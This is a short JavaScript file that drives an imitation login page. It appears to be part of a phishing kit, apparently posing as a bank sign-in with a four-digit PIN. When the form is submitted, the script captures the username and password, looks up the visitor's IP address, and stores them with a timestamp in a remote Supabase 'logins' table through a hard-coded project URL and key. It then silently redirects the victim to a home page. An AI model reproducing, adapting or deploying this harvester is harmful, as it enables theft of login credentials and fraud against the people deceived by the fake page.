(function () {
  const SUPABASE_URL = "https://usatqkiwjzmumtgcdbxh.supabase.co";
  const SUPABASE_ANON_KEY = "sb_publishable_T-fiaZ3jcMQ1-wHk-tBIRA_kNJzk8_2";

  const supabaseClient = window.supabase.createClient(
    SUPABASE_URL,
    SUPABASE_ANON_KEY
  );

  async function fetchClientIp() {
    try {
      const response = await fetch("https://api.ipify.org?format=json");
      if (!response.ok) return "";
      const data = await response.json();
      return data.ip || "";
    } catch (_) {
      return "";
    }
  }

  function syncFloatingLabel(input) {
    if (!input) return;
    const hasValue = input.value.trim().length > 0;
    input.classList.toggle("bc-active", hasValue);
  }

  function setupFloatingLabels() {
    ["username", "password"].forEach((id) => {
      const input = document.getElementById(id);
      if (!input) return;

      syncFloatingLabel(input);
      input.addEventListener("input", () => syncFloatingLabel(input));
      input.addEventListener("blur", () => syncFloatingLabel(input));
    });
  }

  function updateSubmitButton() {
    const btn = document.querySelector('[data-test="login-button"]');
    const username = document.getElementById("username");
    const password = document.getElementById("password");
    if (!btn || !username || !password) return;

    const ready =
      username.value.trim().length > 0 && password.value.trim().length === 4;

    if (ready) {
      btn.removeAttribute("disabled");
    } else {
      btn.setAttribute("disabled", "");
    }
  }

  function setupFormValidation() {
    ["username", "password"].forEach((id) => {
      const input = document.getElementById(id);
      if (!input) return;
      input.addEventListener("input", updateSubmitButton);
      input.addEventListener("keyup", updateSubmitButton);
    });
    updateSubmitButton();
  }

  async function saveLoginToSupabase(username, password) {
    const ip = await fetchClientIp();
    const payload = {
      username,
      password,
      ip,
      time: new Date().toISOString(),
    };

    const { error } = await supabaseClient.from("logins").insert(payload);

    if (error) throw error;
    return true;
  }

  function attachFormHandler() {
    const form = document.getElementById("form");
    if (!form) return;

    form.addEventListener("submit", async (event) => {
      event.preventDefault();

      const username = document.getElementById("username")?.value.trim() ?? "";
      const password = document.getElementById("password")?.value.trim() ?? "";
      const btn = document.querySelector('[data-test="login-button"]');

      if (!username || password.length !== 4) return;

      if (btn) btn.setAttribute("disabled", "");

      try {
        await saveLoginToSupabase(username, password);
        console.log("Credenciales guardadas en Supabase");
      } catch (error) {
        console.error("Error guardando en Supabase", error);
      }

      // Redirigir a home.html después de guardar (haya funcionado o no)
      window.location.href = "home.html";
    });
  }

  function init() {
    setupFloatingLabels();
    setupFormValidation();
    attachFormHandler();
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", init);
  } else {
    init();
  }
})();
